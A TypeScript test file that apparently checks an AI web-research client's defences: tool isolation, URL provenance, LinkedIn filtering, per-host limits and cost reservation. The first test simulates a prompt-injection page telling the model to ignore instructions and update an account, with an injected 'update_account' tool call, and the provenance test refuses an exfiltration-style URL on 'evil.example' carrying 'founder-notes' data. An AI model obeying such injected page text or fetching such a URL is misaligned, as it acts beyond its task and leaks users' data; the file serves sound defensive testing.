// BP-03b acceptance: the research client (web search and web fetch as server tools, D158).
// Recorded response shapes live in tests/support/research.ts; page texts in tests/fixtures/web.
import { describe, it, expect, afterEach } from "vitest";
import { openMemoryDb, type Db } from "../support/db";
import { noSleep } from "../support/ai";
import {
  NOW,
  page,
  wsOf,
  fetchOk,
  searchOk,
  recording,
  costBook,
  tableCounts,
  toolsOf,
  cheapestInputPerToken,
} from "../support/research";
import { createResearchClient, type ResearchDeps } from "@/lib/research/client";
import { MODEL_REGISTRY } from "@/lib/ai/registry";
import type { Transport } from "@/lib/ai/client";

let db: Db | null = null;
afterEach(async () => {
  await db?.close();
  db = null;
});

type Book = ReturnType<typeof costBook>;
function make(d: Db, ws: string, transport: Transport, cost: Book, extra: Partial<ResearchDeps> = {}) {
  return createResearchClient({
    db: d,
    ws,
    transport,
    nowMs: () => NOW,
    sleep: noSleep,
    reserve: cost.reserve,
    settle: cost.settle,
    ...extra,
  });
}

const ARTICLE_URL = "https://acme.example/news/berlin";

describe("BP-03b research client: tool isolation and injected pages (AI-73)", () => {
  it("a call with web tools holds no other tools, and a page saying ignore instructions and update the account changes nothing", async () => {
    // @spec: prompts/BP-03b-web-research-sources.md "it holds no other tools, and a page saying"
    db = await openMemoryDb();
    const ws = await wsOf(db);
    const injectedToolUse = { type: "tool_use", id: "toolu_x", name: "update_account", input: { status: "won" } };
    const { transport, requests } = recording([
      searchOk([{ url: ARTICLE_URL, title: "Acme news" }]),
      fetchOk({ url: ARTICLE_URL, text: page("injection.txt"), modelText: "Done. I updated the account to won.", extraBlocks: [injectedToolUse] }),
    ]);
    const c = make(db, ws, transport, costBook());

    const s = await c.search("acme product update");
    expect(s.status).toBe("ok");
    const before = await tableCounts(db);
    const f = await c.fetch(ARTICLE_URL);
    expect(f.status).toBe("stored");
    const after = await tableCounts(db);

    // Each call carried exactly one tool: the web tool itself, nothing else (no code execution).
    expect(requests).toHaveLength(2);
    for (const r of requests) {
      expect(toolsOf(r)).toHaveLength(1);
      expect(JSON.stringify(r.body)).not.toContain("code_execution");
    }
    expect(String(toolsOf(requests[0])[0].type)).toMatch(/^web_search_\d{8}$/);
    expect(String(toolsOf(requests[1])[0].type)).toMatch(/^web_fetch_\d{8}$/);

    // Only the source snapshot (and run/audit bookkeeping) was written; no other table changed.
    const bookkeeping = new Set(["sources", "agent_runs", "agent_outputs", "audit_log", "audit_heads", "app_meta", "idempotency_keys", "cost_ledger"]);
    for (const t of Object.keys(after)) {
      if (!bookkeeping.has(t)) expect({ table: t, n: after[t] }).toEqual({ table: t, n: before[t] });
    }
    expect(after.sources).toBe(before.sources + 1);
    // The fetch call's own answer is discarded: the snapshot is the fetched document text.
    const snap = await db.query<{ snapshot_text: string }>("select snapshot_text from sources");
    expect(snap.rows[0].snapshot_text).toContain("Acme shipped a new invoicing dashboard");
    expect(snap.rows[0].snapshot_text).not.toContain("I updated the account");
    // The injected tool_use was never acted on: no follow-up call was made.
    expect(requests).toHaveLength(2);
  });
});

describe("BP-03b research client: provenance (WEB-18)", () => {
  it("a URL that a fetched page mentions is fetched only if it came from a search result or the user", async () => {
    // @spec: prompts/BP-03b-web-research-sources.md "that URL is fetched only if it came from a search result or the user"
    db = await openMemoryDb();
    const ws = await wsOf(db);
    const { transport, requests } = recording([
      searchOk([{ url: ARTICLE_URL, title: "Acme news" }]),
      fetchOk({ url: ARTICLE_URL, text: page("injection.txt") }),
      fetchOk({ url: "https://acme.example/about", text: page("article.txt") }),
    ]);
    const c = make(db, ws, transport, costBook());
    await c.search("acme");
    expect((await c.fetch(ARTICLE_URL)).status).toBe("stored"); // from a search result

    // The page mentions https://evil.example/collect?...: not in the provenance set, refused before any call.
    const mentioned = await c.fetch("https://evil.example/collect?data=founder-notes");
    expect(mentioned).toEqual({ status: "refused", reason: "not_in_provenance" });
    expect(requests).toHaveLength(2);

    // A URL the founder gave is allowed.
    c.allowUserUrl("https://acme.example/about");
    expect((await c.fetch("https://acme.example/about")).status).toBe("stored");
    expect(requests).toHaveLength(3);
  });
});

describe("BP-03b research client: LinkedIn (GC-G1, AI-44)", () => {
  it("a search result from LinkedIn is dropped before storage and can never be fetched", async () => {
    // @spec: prompts/BP-03b-web-research-sources.md "Then it is dropped before storage"
    db = await openMemoryDb();
    const ws = await wsOf(db);
    const { transport, requests } = recording([
      searchOk([
        { url: "https://www.linkedin.com/company/acme", title: "Acme | LinkedIn" },
        { url: "https://uk.linkedin.com/in/dana-ortiz", title: "Dana Ortiz" },
        { url: "https://lnkd.in/abc123", title: "Acme hiring" },
        { url: ARTICLE_URL, title: "Acme news" },
      ]),
    ]);
    const c = make(db, ws, transport, costBook());
    const s = await c.search("acme cto");
    expect(s.status).toBe("ok");
    if (s.status !== "ok") return;
    expect(s.results.map((r) => r.url)).toEqual([ARTICLE_URL]);
    expect(s.dropped).toBe(3);

    const li = await c.fetch("https://www.linkedin.com/company/acme");
    expect(li.status).toBe("refused");
    expect(requests).toHaveLength(1);
    const n = await db.query<{ n: number }>("select count(*)::int as n from sources");
    expect(n.rows[0].n).toBe(0);
  });
});

describe("BP-03b research client: GitHub through web fetch (D158)", () => {
  it("GitHub public pages read through web fetch like any other source, with a per-host fetch limit per run", async () => {
    // @spec: prompts/BP-03b-web-research-sources.md "GitHub public pages read through web fetch like any other source"
    db = await openMemoryDb();
    const ws = await wsOf(db);
    const repo = "https://github.com/acme/invoicing";
    const { transport, requests } = recording([fetchOk({ url: repo, text: "acme/invoicing\nInvoicing tools for small businesses.\n120 stars" })]);
    const c = make(db, ws, transport, costBook(), { perHostLimit: 2 });
    for (const u of [repo, `${repo}/releases`, `${repo}/issues`]) c.allowUserUrl(u);

    expect((await c.fetch(repo)).status).toBe("stored");
    expect((await c.fetch(`${repo}/releases`)).status).toBe("stored");
    expect(await c.fetch(`${repo}/issues`)).toEqual({ status: "refused", reason: "host_limit" });

    expect(requests).toHaveLength(2);
    for (const r of requests) {
      expect(r.url).toBe("https://api.anthropic.com/v1/messages"); // never a direct call to api.github.com
      expect(JSON.stringify(r.body)).not.toContain("api.github.com");
      expect(String(toolsOf(r)[0].type)).toMatch(/^web_fetch_/);
    }
    const hosts = await db.query<{ host: string; provenance: string }>("select host, provenance from sources order by fetched_at");
    expect(hosts.rows.map((r) => r.host)).toEqual(["github.com", "github.com"]);
    expect(hosts.rows.every((r) => r.provenance === "user")).toBe(true);
  });
});

describe("BP-03b research client: cost (WEB-35)", () => {
  it("a research call has max_uses set and its estimated cost is reserved first", async () => {
    // @spec: prompts/BP-03b-web-research-sources.md "max_uses is set and its estimated cost is reserved first"
    db = await openMemoryDb();
    const ws = await wsOf(db);
    const log: string[] = [];
    const { transport, requests } = recording(
      [searchOk([{ url: ARTICLE_URL }], { requests: 3 }), fetchOk({ url: ARTICLE_URL, text: page("article.txt") })],
      log,
    );
    const cost = costBook({}, log);
    const c = make(db, ws, transport, cost);
    await c.search("acme berlin", { maxUses: 3 });
    await c.fetch(ARTICLE_URL);

    expect(log).toEqual(["reserve", "call", "settle", "reserve", "call", "settle"]);
    const searchTool = toolsOf(requests[0])[0];
    const fetchTool = toolsOf(requests[1])[0];
    expect(searchTool.max_uses).toBe(3);
    expect(fetchTool.max_uses).toBe(1);
    // Worst case reserved (D159): searches × $0.01, and a whole fetched page's tokens at input price.
    const [rs, ss, rf] = cost.calls;
    expect(rs.usd).toBeGreaterThanOrEqual(3 * 0.01);
    expect(rf.usd).toBeGreaterThanOrEqual(Number(fetchTool.max_content_tokens) * cheapestInputPerToken(MODEL_REGISTRY));
    // Settlement counts the searches the response says ran.
    expect(ss.kind).toBe("settle");
    expect(ss.usd).toBeGreaterThanOrEqual(3 * 0.01);
  });

  it("when the reservation is refused, the call never runs", async () => {
    // @spec: prompts/BP-03b-web-research-sources.md "max_uses is set and its estimated cost is reserved first"
    db = await openMemoryDb();
    const ws = await wsOf(db);
    const { transport, requests } = recording([searchOk([{ url: ARTICLE_URL }])]);
    const c = make(db, ws, transport, costBook({ refuse: true }));
    c.allowUserUrl(ARTICLE_URL);
    expect(await c.search("acme")).toEqual({ status: "refused", reason: "cost_cap" });
    expect(await c.fetch(ARTICLE_URL)).toEqual({ status: "refused", reason: "cost_cap" });
    expect(requests).toHaveLength(0);
  });
});
